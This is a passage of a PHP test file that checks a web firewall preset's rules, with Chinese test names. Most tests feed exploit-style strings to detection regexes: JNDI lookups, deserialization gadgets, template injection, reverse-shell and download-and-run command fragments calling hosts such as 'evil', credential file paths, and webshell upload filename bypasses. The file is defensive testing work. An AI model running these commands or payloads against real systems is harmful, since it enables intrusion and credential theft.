		&& preg_match($exploitRe, 'normal-value') === 0);
	preset_check('漏洞利用正则扩展覆盖 SpEL/OGNL 算术表达式',
		is_string($exploit)
		&& preg_match($exploitRe, '#{7*7}') === 1
		&& preg_match($exploitRe, '*{7+7}') === 1
		&& preg_match($exploitRe, 'normal-value') === 0);
	preset_check('漏洞利用正则扩展覆盖 Java 十六进制序列化/模板算术/容器云凭据与 LOLBins',
		is_string($exploit)
		&& strpos($exploit, '[aA][cC][eE][dD]0005') !== false
		&& strpos($exploit, 'secrets/kubernetes\\.io/serviceaccount') !== false
		&& preg_match($exploitRe, 'aced0005') === 1
		&& preg_match($exploitRe, '{{7*7}}') === 1
		&& preg_match($exploitRe, '/var/run/secrets/kubernetes.io/serviceaccount/token') === 1
		&& preg_match($exploitRe, '/.config/gcloud/credentials') === 1
		&& preg_match($exploitRe, '/.azure/accessTokens.json') === 1
		&& preg_match($exploitRe, 'http://metadata.tencentyun.com/latest') === 1
		&& preg_match($exploitRe, '/proc/sysrq-trigger') === 1
		&& preg_match($exploitRe, 'cmd /k whoami') === 1
		&& preg_match($exploitRe, 'certutil -decode a.b64 a.exe') === 1
		&& preg_match($exploitRe, 'normal-value') === 0);
	preset_check('漏洞利用正则扩展覆盖容器运行时 socket/多类 SSH 密钥/Log4j Lookup 与 PHP 自定义序列化',
		is_string($exploit)
		&& strpos($exploit, 'containerd\\.sock') !== false
		&& strpos($exploit, 'crio\\.sock') !== false
		&& strpos($exploit, 'H4sIA') !== false
		&& preg_match($exploitRe, '/run/containerd/containerd.sock') === 1
		&& preg_match($exploitRe, '/run/crio/crio.sock') === 1
		&& preg_match($exploitRe, '/.ssh/id_ed25519') === 1
		&& preg_match($exploitRe, '/.aws/config') === 1
		&& preg_match($exploitRe, 'http://kubernetes.default.svc/api') === 1
		&& preg_match($exploitRe, 'H4sIAABCSDF') === 1
		&& preg_match($exploitRe, '${java:version}') === 1
		&& preg_match($exploitRe, '${docker:containerId}') === 1
		&& preg_match($exploitRe, 'C:11:"ArrayObject":1:{') === 1
		&& preg_match($exploitRe, 'iex(New-Object Net.WebClient)') === 1
		&& preg_match($exploitRe, 'normal-value') === 0);
	preset_check('漏洞利用正则扩展覆盖无 ${} JNDI/ERB 算术/mkfifo 反连/create_function 与外部 DTD',
		is_string($exploit)
		&& preg_match($exploitRe, 'jndi:ldap://evil/a') === 1
		&& preg_match($exploitRe, '<%= 7*7 %>') === 1
		&& preg_match($exploitRe, 'mkfifo /tmp/f; cat /tmp/f') === 1
		&& preg_match($exploitRe, 'create_function($a,$b)') === 1
		&& preg_match($exploitRe, 'SYSTEM "http://evil/a.dtd">') === 1
		&& preg_match($exploitRe, 'normal-value') === 0);
	preset_check('漏洞利用正则扩展覆盖 Fastjson @type 类前缀与 PowerShell -ec / shell -i',
		is_string($exploit)
		&& preg_match($exploitRe, '{"@type":"java.lang.AutoCloseable","x":1}') === 1
		&& preg_match($exploitRe, '{"@type":"org.apache.xbean.propertyeditor.JndiConverter"}') === 1
		&& preg_match($exploitRe, '{"@type":"Person"}') === 0
		&& preg_match($exploitRe, 'powershell -ec SQBFAFgASQBFAFgA') === 1
		&& preg_match($exploitRe, 'bash -i >& /tmp/x 0<&1') === 1
		&& preg_match($exploitRe, 'normal-value') === 0);
	preset_check('漏洞利用正则扩展覆盖 Java/.NET 反序列化链、原型污染与 nis/corbaname JNDI',
		is_string($exploit)
		&& preg_match($exploitRe, 'org.apache.commons.collections.functors.InvokerTransformer') === 1
		&& preg_match($exploitRe, 'BeanComparator') === 1
		&& preg_match($exploitRe, 'TypeConfuseDelegate') === 1
		&& preg_match($exploitRe, 'ObjectStateFormatter') === 1
		&& preg_match($exploitRe, '__proto__[polluted]=1') === 1
		&& preg_match($exploitRe, 'constructor.prototype.x=1') === 1
		&& preg_match($exploitRe, 'nis://127.0.0.1/a') === 1
		&& preg_match($exploitRe, 'corbaname:iiop:127.0.0.1#x') === 1
		&& preg_match($exploitRe, '/.kube/config') === 1
		&& preg_match($exploitRe, '/.docker/config.json') === 1
		&& preg_match($exploitRe, 'http://metadata.azure.internal/latest') === 1
		&& preg_match($exploitRe, 'normal-value') === 0);
	preset_check('漏洞利用正则扩展覆盖 XStream 反序列化标签与 preg_replace /e',
		is_string($exploit)
		&& preg_match($exploitRe, '<dynamic-proxy><interface>java.lang.Runnable</interface>') === 1
		&& preg_match($exploitRe, '<java.util.PriorityQueue serialization="custom">') === 1
		&& preg_match($exploitRe, "preg_replace('/x/e', \$a, \$b)") === 1
		&& preg_match($exploitRe, 'normal-value') === 0);
	preset_check('漏洞利用正则扩展覆盖 JSP EL pageContext 与 file://localhost/双斜杠变体',
		is_string($exploit)
		&& preg_match($exploitRe, '${pageContext.request.getSession()}') === 1
		&& preg_match($exploitRe, 'file://localhost/etc/passwd') === 1
		&& preg_match($exploitRe, 'file://etc/passwd') === 1
		&& preg_match($exploitRe, 'file:///etc/passwd') === 1
		&& preg_match($exploitRe, 'file://example.com/a') === 0
		&& preg_match($exploitRe, 'normal-value') === 0);
	preset_check('漏洞利用正则扩展覆盖 Kubernetes 管理凭据/run/secrets 与 shell 历史文件',
		is_string($exploit)
		&& preg_match($exploitRe, '/etc/kubernetes/admin.conf') === 1
		&& preg_match($exploitRe, '/run/secrets/db_password') === 1
		&& preg_match($exploitRe, '/root/.bash_history') === 1
		&& preg_match($exploitRe, '/home/u/.zsh_history') === 1
		&& preg_match($exploitRe, '/home/u/.mysql_history') === 1
		&& preg_match($exploitRe, 'normal-value') === 0);
	preset_check('漏洞利用正则扩展覆盖 BCEL ClassLoader 与 PowerShell 隐藏窗口参数',
		is_string($exploit)
		&& preg_match($exploitRe, '$$BCEL$$$l$8b$I$A$A$A$A') === 1
		&& preg_match($exploitRe, 'powershell -w hidden -nop') === 1
		&& preg_match($exploitRe, 'pwsh -windowstyle hidden -nop') === 1
		&& preg_match($exploitRe, 'normal-value') === 0);
	preset_check('漏洞利用正则扩展覆盖 /etc/sudoers/crontab、Java 链类与 msiexec/installutil/forfiles',
		is_string($exploit)
		&& preg_match($exploitRe, '/etc/sudoers') === 1
		&& preg_match($exploitRe, '/etc/crontab') === 1
		&& preg_match($exploitRe, 'AnnotationInvocationHandler') === 1
		&& preg_match($exploitRe, 'TiedMapEntry') === 1
		&& preg_match($exploitRe, 'MethodClosure') === 1
		&& preg_match($exploitRe, 'msiexec /i http://evil/a.msi') === 1
		&& preg_match($exploitRe, 'installutil http://evil/a.exe') === 1
		&& preg_match($exploitRe, 'forfiles /p c:\\ /c calc') === 1
		&& preg_match($exploitRe, 'normal-value') === 0);
	preset_check('漏洞利用正则扩展覆盖回环 SSRF、ld.so.preload 与 authorized_keys',
		is_string($exploit)
		&& preg_match($exploitRe, 'http://127.0.0.1:8080/admin') === 1
		&& preg_match($exploitRe, 'http://localhost/') === 1
		&& preg_match($exploitRe, 'http://[::1]/') === 1
		&& preg_match($exploitRe, 'http://0.0.0.0/') === 1
		&& preg_match($exploitRe, 'http://example.com/') === 0
		&& preg_match($exploitRe, '/etc/ld.so.preload') === 1
		&& preg_match($exploitRe, '/root/.ssh/authorized_keys') === 1
		&& preg_match($exploitRe, 'normal-value') === 0);
	preset_check('漏洞利用正则扩展覆盖 /var/log/auth.log、secure/syslog 与 .ssh/config',
		is_string($exploit)
		&& preg_match($exploitRe, '/var/log/auth.log') === 1
		&& preg_match($exploitRe, '/var/log/secure') === 1
		&& preg_match($exploitRe, '/var/log/syslog') === 1
		&& preg_match($exploitRe, '/home/u/.ssh/config') === 1
		&& preg_match($exploitRe, 'normal-value') === 0);
	preset_check('漏洞利用正则扩展覆盖 JRMP 反序列化监听/客户端、ScriptEngineManager 与 /proc/self/cwd',
		is_string($exploit)
		&& preg_match($exploitRe, 'JRMPClient') === 1
		&& preg_match($exploitRe, 'JRMPListener') === 1
		&& preg_match($exploitRe, 'javax.script.ScriptEngineManager') === 1
		&& preg_match($exploitRe, '/proc/self/cwd') === 1
		&& preg_match($exploitRe, 'normal-value') === 0);
	preset_check('漏洞利用正则扩展覆盖 Python/Node 命令执行调用',
		is_string($exploit)
		&& preg_match($exploitRe, "os.system('id')") === 1
		&& preg_match($exploitRe, "subprocess.Popen(['id'])") === 1
		&& preg_match($exploitRe, "require('child_process').exec('id')") === 1
		&& preg_match($exploitRe, "child_process.execSync('id')") === 1
		&& preg_match($exploitRe, 'normal-value') === 0);
	preset_check('漏洞利用正则扩展覆盖 resolv.conf/hostname/proc/version 与 cgroup 挂载',
		is_string($exploit)
		&& preg_match($exploitRe, '/etc/resolv.conf') === 1
		&& preg_match($exploitRe, '/etc/hostname') === 1
		&& preg_match($exploitRe, '/proc/version') === 1
		&& preg_match($exploitRe, '/sys/fs/cgroup') === 1
		&& preg_match($exploitRe, 'normal-value') === 0);
	preset_check('漏洞利用正则扩展覆盖 ssh_host 私钥/ssl private 与 ConvertedClosure/SerializableTypeWrapper',
		is_string($exploit)
		&& preg_match($exploitRe, '/etc/ssh/ssh_host_rsa_key') === 1
		&& preg_match($exploitRe, '/etc/ssh/ssh_host_ed25519_key') === 1
		&& preg_match($exploitRe, '/etc/ssl/private/key.pem') === 1
		&& preg_match($exploitRe, 'ConvertedClosure') === 1
		&& preg_match($exploitRe, 'SerializableTypeWrapper') === 1
		&& preg_match($exploitRe, 'normal-value') === 0);
	preset_check('漏洞利用正则扩展覆盖 SSH/DB/Web 服务器配置、proc/net 与 Windows SAM 敏感文件',
		is_string($exploit)
		&& preg_match($exploitRe, '/etc/ssh/sshd_config') === 1
		&& preg_match($exploitRe, '/etc/mysql/debian.cnf') === 1
		&& preg_match($exploitRe, '/etc/redis/redis.conf') === 1
		&& preg_match($exploitRe, '/etc/nginx/nginx.conf') === 1
		&& preg_match($exploitRe, '/etc/postgresql/15/main/pg_hba.conf') === 1
		&& preg_match($exploitRe, '/proc/net/arp') === 1
		&& preg_match($exploitRe, '/proc/net/route') === 1
		&& preg_match($exploitRe, 'C:/Windows/System32/config/SAM') === 1
		&& preg_match($exploitRe, 'normal-value') === 0);
	preset_check('漏洞利用正则扩展覆盖动态 include/call_user_func/base64_decode 与反序列化 gadget',
		is_string($exploit)
		&& preg_match($exploitRe, 'include($_GET[x])') === 1
		&& preg_match($exploitRe, 'require_once($_POST[x])') === 1
		&& preg_match($exploitRe, 'call_user_func($_REQUEST[cmd])') === 1
		&& preg_match($exploitRe, 'base64_decode($_COOKIE[x])') === 1
		&& preg_match($exploitRe, 'BadAttributeValueExpException') === 1
		&& preg_match($exploitRe, 'SignedObject') === 1
		&& preg_match($exploitRe, 'ToStringBean') === 1
		&& preg_match($exploitRe, 'PoolBackedDataSource') === 1
		&& preg_match($exploitRe, 'normal-value') === 0);
	preset_check('漏洞利用正则扩展覆盖 tftp/jar/netdoc/telnet SSRF 协议',
		is_string($exploit)
		&& preg_match($exploitRe, 'tftp://evil.example/x') === 1
		&& preg_match($exploitRe, 'jar:http://evil.example/x!/') === 1
		&& preg_match($exploitRe, 'netdoc://fileserver/share') === 1
		&& preg_match($exploitRe, 'telnet://evil.example/') === 1
		&& preg_match($exploitRe, 'normal-value') === 0);
	preset_check('漏洞利用正则扩展覆盖 unserialize/eval(base64_decode) 与 FreeMarker/JSP 指令注入',
		is_string($exploit)
		&& preg_match($exploitRe, 'unserialize($_GET[x])') === 1
		&& preg_match($exploitRe, 'unserialize($_COOKIE[x])') === 1
		&& preg_match($exploitRe, "eval(base64_decode('c3lzdGVtKCdpZCcpOw=='))") === 1
		&& preg_match($exploitRe, '<#assign x="freemarker.template.utility.Execute">') === 1
		&& preg_match($exploitRe, '<#include "x">') === 1
		&& preg_match($exploitRe, '<% Runtime.getRuntime() %>') === 1
		&& preg_match($exploitRe, 'normal-value') === 0);
	preset_check('漏洞利用正则扩展覆盖 JtaTransactionManager/UnicastRemoteObject/PropertysetItem 反序列化 gadget',
		is_string($exploit)
		&& preg_match($exploitRe, 'JtaTransactionManager') === 1
		&& preg_match($exploitRe, 'UnicastRemoteObject') === 1
		&& preg_match($exploitRe, 'PropertysetItem') === 1
		&& preg_match($exploitRe, 'normal-value') === 0);
	preset_check('漏洞利用正则扩展覆盖 gshadow/cron/docker/日志与内核 proc 敏感文件',
		is_string($exploit)
		&& preg_match($exploitRe, '/etc/gshadow') === 1
		&& preg_match($exploitRe, '/etc/passwd-') === 1
		&& preg_match($exploitRe, '/etc/docker/daemon.json') === 1
		&& preg_match($exploitRe, '/etc/containerd/config.toml') === 1
		&& preg_match($exploitRe, '/etc/cron.d/backdoor') === 1
		&& preg_match($exploitRe, '/var/log/nginx/access.log') === 1
		&& preg_match($exploitRe, '/proc/kallsyms') === 1
		&& preg_match($exploitRe, '/proc/modules') === 1
		&& preg_match($exploitRe, 'C:/Windows/System32/drivers/etc/hosts') === 1
		&& preg_match($exploitRe, 'normal-value') === 0);
	preset_check('漏洞利用正则扩展覆盖文件写入 Webshell/lua -e/Thymeleaf/mb_ereg_replace 与 shell 子串绕过',
		is_string($exploit)
		&& preg_match($exploitRe, 'file_put_contents($_GET[x])') === 1
		&& preg_match($exploitRe, 'fwrite($f, $_POST[x])') === 1
		&& preg_match($exploitRe, 'lua -e os.execute(1)') === 1
		&& preg_match($exploitRe, '__${T(java.lang.Runtime).getRuntime().exec(1)}__') === 1
		&& preg_match($exploitRe, "mb_ereg_replace('/.*/e', 'system(1)', 'a')") === 1
		&& preg_match($exploitRe, '${PATH:0:1}etc${PATH:0:1}passwd') === 1
		&& preg_match($exploitRe, 'normal-value') === 0);
	preset_check('漏洞利用正则扩展覆盖 TypedValue/XThis 反序列化 gadget',
		is_string($exploit)
		&& preg_match($exploitRe, 'TypedValue') === 1
		&& preg_match($exploitRe, 'XThis') === 1
		&& preg_match($exploitRe, 'normal-value') === 0);
	preset_check('防 CC 挑战页包含引擎占位符与 HTTP 头',
		strpos($api->challengeHtml(), 'HTTP/1.1 200 OK') === 0
		&& strpos($api->challengeHtml(), 'cbk_defender_') !== false);
	preset_check('防 CC 挑战页附加 nosniff/SAMEORIGIN/no-referrer 安全头',
		strpos($api->challengeHtml(), 'X-Content-Type-Options: nosniff') !== false
		&& strpos($api->challengeHtml(), 'X-Frame-Options: SAMEORIGIN') !== false
		&& strpos($api->challengeHtml(), 'Referrer-Policy: no-referrer') !== false);
	preset_check('防 CC 挑战页下发 CSP 限制外部资源与基址劫持',
		strpos($api->challengeHtml(), "Content-Security-Policy: default-src 'none'") !== false
		&& strpos($api->challengeHtml(), "script-src 'unsafe-inline'") !== false
		&& strpos($api->challengeHtml(), "base-uri 'none'") !== false);
	preset_check('防 CC 挑战页附加 Permissions-Policy 与 COOP 防能力滥用/跨源窗口',
		strpos($api->challengeHtml(), 'Permissions-Policy: geolocation=()') !== false
		&& strpos($api->challengeHtml(), 'Cross-Origin-Opener-Policy: same-origin-allow-popups') !== false
		&& strpos($api->challengeHtml(), 'X-Permitted-Cross-Domain-Policies: none') !== false);
	preset_check('防 CC 挑战页 Permissions-Policy 同步禁用隐私追踪/归因能力',
		strpos($api->challengeHtml(), 'interest-cohort=()') !== false
		&& strpos($api->challengeHtml(), 'browsing-topics=()') !== false
		&& strpos($api->challengeHtml(), 'private-state-token-issuance=()') !== false);
	preset_check('防 CC 挑战页禁止搜索引擎索引',
		strpos($api->challengeHtml(), 'X-Robots-Tag: noindex, nofollow') !== false);
	preset_check('防 CC 挑战页补充 DNS 预取/源隔离/下载隔离与 CSP 表单/插件/框架限制',
		strpos($api->challengeHtml(), 'X-DNS-Prefetch-Control: off') !== false
		&& strpos($api->challengeHtml(), 'Origin-Agent-Cluster: ?1') !== false
		&& strpos($api->challengeHtml(), 'X-Download-Options: noopen') !== false
		&& strpos($api->challengeHtml(), "object-src 'none'") !== false
		&& strpos($api->challengeHtml(), "frame-src 'none'") !== false
		&& strpos($api->challengeHtml(), "form-action 'none'") !== false);
	preset_check('动态静态资源白名单覆盖现代媒体字体',
		strpos(SecpresetAPI::STATIC_EXTS, 'avif') !== false
		&& strpos(SecpresetAPI::STATIC_EXTS, 'bmp') !== false
		&& strpos(SecpresetAPI::STATIC_EXTS, 'otf') !== false
		&& strpos(SecpresetAPI::STATIC_EXTS, 'webm') !== false
		&& strpos(SecpresetAPI::STATIC_EXTS, 'mp4') !== false
		&& strpos(SecpresetAPI::STATIC_EXTS, 'mp3') !== false
		&& strpos(SecpresetAPI::STATIC_EXTS, 'ogg') !== false
		&& strpos(SecpresetAPI::STATIC_EXTS, 'wav') !== false);

	/* ── 首次应用 ── */
	$GLOBALS['pf_state'] = array();
	$GLOBALS['pf_calls'] = array();
	$GLOBALS['pf_apicalls'] = array();
	$res = $api->applyToVhost('site1', 'strict');
	preset_check('首次严格应用成功', is_array($res) && !empty($res['ok']));
	preset_check('首次严格应用标记 changed', !empty($res['changed']));
	preset_check('首次严格应用 17 项功能全部 applied',
		isset($res['features']) && count($res['features']) === 17
		&& count(array_keys($res['features'], 'applied', true)) === 17);

	$chains = array();
	$mounts = array();
	foreach ($GLOBALS['pf_calls'] as $call) {
		if ($call['method'] !== 'addChain') {
			continue;
		}
		$table = $call['args'][0];
		$arr = $call['args'][1];
		$models = $call['args'][2];
		if ($table === 'BEGIN') {
			$mounts[isset($arr['name']) ? $arr['name'] : ''] = $arr;
		}
		else {
			$key = (isset($arr['name']) && $arr['name'] !== '') ? $arr['name'] : $table;
			$chains[$key] = array('table' => $table, 'arr' => $arr, 'models' => $models);
		}
	}

	preset_check('BEGIN 挂载了 anticc / anti_sql / anti_up_inject / sec_preset_deny / sec_preset_exploit / sec_preset_limit',
		isset($mounts['!anticc'], $mounts['!anti_sql'], $mounts['!anti_up_inject'], $mounts['!sec_preset_deny'], $mounts['!sec_preset_exploit'], $mounts['!sec_preset_limit'])
		&& $mounts['!anticc']['action'] === 'table:!anticc'
		&& $mounts['!anti_sql']['action'] === 'table:!anti_sql'
		&& $mounts['!anti_up_inject']['action'] === 'table:!anti_up_inject'
		&& $mounts['!sec_preset_deny']['action'] === 'table:!sec_preset_deny'
		&& $mounts['!sec_preset_exploit']['action'] === 'table:!sec_preset_exploit'
		&& $mounts['!sec_preset_limit']['action'] === 'table:!sec_preset_limit');

	$cc = isset($chains['!anticc']) ? $chains['!anticc'] : null;
	preset_check('防 CC 链写入 mark_anti_cc 严格阈值与安全跳转挑战',
		is_array($cc) && isset($cc['models']['mark_anti_cc'])
		&& intval($cc['models']['mark_anti_cc']['request']) === 20
		&& intval($cc['models']['mark_anti_cc']['second']) === 10
		&& intval($cc['models']['mark_anti_cc']['wl']) === 1
		&& strpos(strval($cc['models']['mark_anti_cc']['msg']), 'cbk_defender_') !== false);
	preset_check('防 CC 链带静态资源白名单后缀',
		is_array($cc) && isset($cc['models']['acl_file_ext'])
		&& strpos(strval($cc['models']['acl_file_ext']['v']), 'css|js') !== false
		&& intval($cc['models']['acl_file_ext']['revers']) === 1);

	$ccPath = isset($chains['secpreset_cc_pathinfo_v1']) ? $chains['secpreset_cc_pathinfo_v1'] : null;
	preset_check('防 CC 静态白名单 PATH_INFO 绕过补丁链已写入',
		is_array($ccPath) && $ccPath['table'] === '!anticc'
		&& $ccPath['arr']['action'] === 'continue'
		&& isset($ccPath['models']['acl_file_ext'], $ccPath['models']['acl_reg_path'], $ccPath['models']['mark_anti_cc'])
		&& empty($ccPath['models']['acl_file_ext']['revers'])
		&& strpos($ccPath['models']['acl_file_ext']['v'], 'css|js') !== false
		&& strpos($ccPath['models']['acl_reg_path']['path'], '(php') !== false
		&& intval($ccPath['models']['mark_anti_cc']['request']) === 20
		&& intval($ccPath['models']['mark_anti_cc']['second']) === 10);
	$ccPathRe = is_array($ccPath) && isset($ccPath['models']['acl_reg_path']['path'])
		? '~' . $ccPath['models']['acl_reg_path']['path'] . '~i' : '';
	preset_check('防 CC PATH_INFO 补丁覆盖编码点/编码分隔符/分号/问号绕过',
		$ccPathRe !== ''
		&& preg_match($ccPathRe, '/index.php/foo.css') === 1
		&& preg_match($ccPathRe, '/index.php%2fstyle.css') === 1
		&& preg_match($ccPathRe, '/index.php%5cstyle.css') === 1
		&& preg_match($ccPathRe, '/index%2ephp/app.css') === 1
		&& preg_match($ccPathRe, '/index%252ephp/app.css') === 1
		&& preg_match($ccPathRe, '/index.php;v=1.css') === 1
		&& preg_match($ccPathRe, '/index.php%3bv=1.css') === 1
		&& preg_match($ccPathRe, '/index.php%3fv=1.css') === 1
		&& preg_match($ccPathRe, '/index.php%23x.css') === 1
		&& preg_match($ccPathRe, '/static/app.css') === 0
		&& preg_match($ccPathRe, '/image%2epng') === 0);
	preset_check('防 CC PATH_INFO 补丁覆盖 pht/phtm/phps/jspf/asa/cer/cdx/shtml/shtm/sh/bash/exe/war',
		$ccPathRe !== ''
		&& preg_match($ccPathRe, '/index.pht/app.css') === 1
		&& preg_match($ccPathRe, '/index.phtm/app.css') === 1
		&& preg_match($ccPathRe, '/index.phps/app.css') === 1
		&& preg_match($ccPathRe, '/index.jspf/app.css') === 1
		&& preg_match($ccPathRe, '/index.asa/app.css') === 1
		&& preg_match($ccPathRe, '/index.cer/app.css') === 1
		&& preg_match($ccPathRe, '/index.cdx/app.css') === 1
		&& preg_match($ccPathRe, '/index.shtml/app.css') === 1
		&& preg_match($ccPathRe, '/index.shtm/app.css') === 1
		&& preg_match($ccPathRe, '/index.sh/app.css') === 1
		&& preg_match($ccPathRe, '/index.bash/app.css') === 1
		&& preg_match($ccPathRe, '/index.exe/app.css') === 1
		&& preg_match($ccPathRe, '/index.bat/app.css') === 1
		&& preg_match($ccPathRe, '/index.cmd/app.css') === 1
		&& preg_match($ccPathRe, '/index.ps1/app.css') === 1
		&& preg_match($ccPathRe, '/index.war/app.css') === 1
		&& preg_match($ccPathRe, '/static/app.css') === 0);
	preset_check('防 CC PATH_INFO 补丁覆盖点号/空字节截断静态白名单绕过',
		$ccPathRe !== ''
		&& preg_match($ccPathRe, '/index.php.css') === 1
		&& preg_match($ccPathRe, '/index.php%00.css') === 1
		&& preg_match($ccPathRe, '/index.phtml.bak') === 1
		&& preg_match($ccPathRe, '/static/app.css') === 0);
	preset_check('防 CC PATH_INFO 补丁覆盖编码点号截断',
		$ccPathRe !== ''
		&& preg_match($ccPathRe, '/index.php%2e.css') === 1
		&& preg_match($ccPathRe, '/index.phtml%2ebak') === 1
		&& preg_match($ccPathRe, '/static/app.css') === 0);
	preset_check('防 CC PATH_INFO 补丁覆盖 Unicode 点号编码',
		$ccPathRe !== ''
		&& preg_match($ccPathRe, '/index%u002ephp/app.css') === 1
		&& preg_match($ccPathRe, '/index%uff0ephp/app.css') === 1
		&& preg_match($ccPathRe, '/static/app.css') === 0);
	preset_check('防 CC PATH_INFO 补丁覆盖 ashx/asmx/cfm/jspa 等动态后缀',
		$ccPathRe !== ''
		&& preg_match($ccPathRe, '/index.ashx/app.css') === 1
		&& preg_match($ccPathRe, '/index.asmx/app.css') === 1
		&& preg_match($ccPathRe, '/index.cfm/app.css') === 1
		&& preg_match($ccPathRe, '/index.cfc/app.css') === 1
		&& preg_match($ccPathRe, '/index.jspa/app.css') === 1
		&& preg_match($ccPathRe, '/index.jsw/app.css') === 1
		&& preg_match($ccPathRe, '/index.jsv/app.css') === 1
		&& preg_match($ccPathRe, '/static/app.css') === 0);
	preset_check('防 CC PATH_INFO 补丁覆盖 svc/axd 动态后缀',
		$ccPathRe !== ''
		&& preg_match($ccPathRe, '/index.svc/app.css') === 1
		&& preg_match($ccPathRe, '/index.axd/app.css') === 1
		&& preg_match($ccPathRe, '/static/app.css') === 0);

	$sqlChain = isset($chains['secpreset_sql_v1']) ? $chains['secpreset_sql_v1'] : null;
	preset_check('SQL 链写入 mark_param（utf-8 GET+POST 拦截）',
		is_array($sqlChain) && $sqlChain['table'] === '!anti_sql'
		&& $sqlChain['arr']['action'] === 'deny'
		&& isset($sqlChain['models']['mark_param'])
		&& $sqlChain['models']['mark_param']['value'] === $sql
		&& $sqlChain['models']['mark_param']['charset'] === 'utf-8'
		&& intval($sqlChain['models']['mark_param']['get']) === 1
		&& intval($sqlChain['models']['mark_param']['post']) === 1);
	$sqlNameChain = isset($chains['secpreset_sql_name_v1']) ? $chains['secpreset_sql_name_v1'] : null;
	preset_check('SQL 参数名注入（HPP 名称污染）经 acl_reg_param 拒绝',
		is_array($sqlNameChain) && $sqlNameChain['table'] === '!anti_sql'
		&& $sqlNameChain['arr']['action'] === 'deny'
		&& isset($sqlNameChain['models']['acl_reg_param'])
		&& $sqlNameChain['models']['acl_reg_param']['param'] === $sql
		&& intval($sqlNameChain['models']['acl_reg_param']['nc']) === 1);
	$sqlCookieChain = isset($chains['secpreset_sql_cookie_v1']) ? $chains['secpreset_sql_cookie_v1'] : null;
	preset_check('Cookie 头 SQL 注入/污染经 acl_header 拒绝',
		is_array($sqlCookieChain) && $sqlCookieChain['table'] === '!anti_sql'
		&& $sqlCookieChain['arr']['action'] === 'deny'
		&& isset($sqlCookieChain['models']['acl_header'])
		&& $sqlCookieChain['models']['acl_header']['header'] === 'Cookie'
		&& intval($sqlCookieChain['models']['acl_header']['regex']) === 1
		&& intval($sqlCookieChain['models']['acl_header']['nc']) === 1
		&& $sqlCookieChain['models']['acl_header']['val'] === $sql);
	$sqlHeaderRules = array(
		'secpreset_sql_referer_v1' => 'Referer',
		'secpreset_sql_ua_v1' => 'User-Agent',
		'secpreset_sql_xff_v1' => 'X-Forwarded-For',
	);
	$sqlHeaderOk = true;
	foreach ($sqlHeaderRules as $chainName => $headerName) {
		if (!isset($chains[$chainName])
			|| $chains[$chainName]['table'] !== '!anti_sql'
			|| $chains[$chainName]['arr']['action'] !== 'deny'
			|| !isset($chains[$chainName]['models']['acl_header'])
			|| $chains[$chainName]['models']['acl_header']['header'] !== $headerName
			|| intval($chains[$chainName]['models']['acl_header']['regex']) !== 1
			|| intval($chains[$chainName]['models']['acl_header']['nc']) !== 1
			|| $chains[$chainName]['models']['acl_header']['val'] !== $sql) {
			$sqlHeaderOk = false;
		}
	}
	preset_check('Referer/User-Agent/X-Forwarded-For 头 SQL 注入扫描链已写入', $sqlHeaderOk);
	$sqlPathChain = isset($chains['secpreset_sql_path_v1']) ? $chains['secpreset_sql_path_v1'] : null;
	preset_check('URL 路径 SQL 注入经 acl_reg_path 拒绝',
		is_array($sqlPathChain) && $sqlPathChain['table'] === '!anti_sql'
		&& $sqlPathChain['arr']['action'] === 'deny'
		&& isset($sqlPathChain['models']['acl_reg_path'])
		&& $sqlPathChain['models']['acl_reg_path']['path'] === $sql
		&& intval($sqlPathChain['models']['acl_reg_path']['nc']) === 1);

	$upChain = isset($chains['secpreset_upload_v1']) ? $chains['secpreset_upload_v1'] : null;
	$upFile = is_array($upChain) && isset($upChain['models']['mark_post_file']['filename'])
		? strval($upChain['models']['mark_post_file']['filename']) : '';
	preset_check('上传链写入危险脚本后缀 mark_post_file',
		is_array($upChain) && $upChain['table'] === '!anti_up_inject'
		&& $upChain['arr']['action'] === 'deny'
		&& strpos($upFile, '(php|phtml') !== false
		&& substr($upFile, -1) === '$'
		&& intval($upChain['models']['mark_post_file']['icase']) === 1);
	$upPat = $upFile !== '' ? '~' . $upFile . '~i' : '';
	preset_check('上传规则拦截尾点/空格/分号/ADS 与双扩展名脚本绕过',
		$upPat !== ''
		&& preg_match($upPat, 'shell.php') === 1
		&& preg_match($upPat, 'shell.PHP.') === 1
		&& preg_match($upPat, 'shell.php ') === 1
		&& preg_match($upPat, 'shell.php.jpg') === 1
		&& preg_match($upPat, 'shell.asp;.jpg') === 1
		&& preg_match($upPat, 'shell.php::$DATA') === 1
		&& preg_match($upPat, 'shell.phtml%00.jpg') === 1
		&& preg_match($upPat, 'normal.jpg') === 0
		&& preg_match($upPat, 'archive.zip') === 0);
	preset_check('上传规则拦截 ColdFusion .cfm/.cfc 脚本',
		$upPat !== ''
		&& preg_match($upPat, 'shell.cfm') === 1
		&& preg_match($upPat, 'shell.cfc') === 1
		&& preg_match($upPat, 'normal.jpg') === 0);
	preset_check('上传规则拦截 ashx/asmx/jspa/jsw/jsv 等脚本后缀',
		$upPat !== ''
		&& preg_match($upPat, 'shell.ashx') === 1
		&& preg_match($upPat, 'shell.asmx') === 1
		&& preg_match($upPat, 'shell.jspa') === 1
		&& preg_match($upPat, 'shell.jsw') === 1
		&& preg_match($upPat, 'shell.jsv') === 1
		&& preg_match($upPat, 'normal.jpg') === 0);
	preset_check('上传规则拦截 WCF/ASP.NET .svc/.axd 脚本后缀',
		$upPat !== ''
		&& preg_match($upPat, 'shell.svc') === 1
		&& preg_match($upPat, 'shell.axd') === 1
		&& preg_match($upPat, 'normal.jpg') === 0);
	preset_check('上传规则拒绝 .htaccess/.user.ini/web.config 等执行配置上传',
		$upPat !== ''
		&& preg_match($upPat, '.htaccess') === 1
		&& preg_match($upPat, 'upload/.htaccess') === 1
		&& preg_match($upPat, '.user.ini') === 1
		&& preg_match($upPat, 'web.config') === 1);
	preset_check('上传规则拒绝 web.config 尾点与 ADS 变体',
		$upPat !== ''
		&& preg_match($upPat, 'web.config.') === 1
		&& preg_match($upPat, 'web.config::$DATA') === 1
		&& preg_match($upPat, 'upload/web.config.bak') === 1
		&& preg_match($upPat, 'normal.jpg') === 0);
	preset_check('上传规则扩展拦截 pht/phtm/phps/jspf/war/shtml/cer 与 php.ini/.vimrc',
		$upPat !== ''
		&& preg_match($upPat, 'shell.pht') === 1
		&& preg_match($upPat, 'shell.phtm') === 1
		&& preg_match($upPat, 'shell.phps') === 1
		&& preg_match($upPat, 'shell.jspf') === 1
		&& preg_match($upPat, 'shell.war') === 1
		&& preg_match($upPat, 'shell.shtml') === 1
		&& preg_match($upPat, 'shell.cer') === 1
		&& preg_match($upPat, 'php.ini') === 1
		&& preg_match($upPat, '.vimrc') === 1
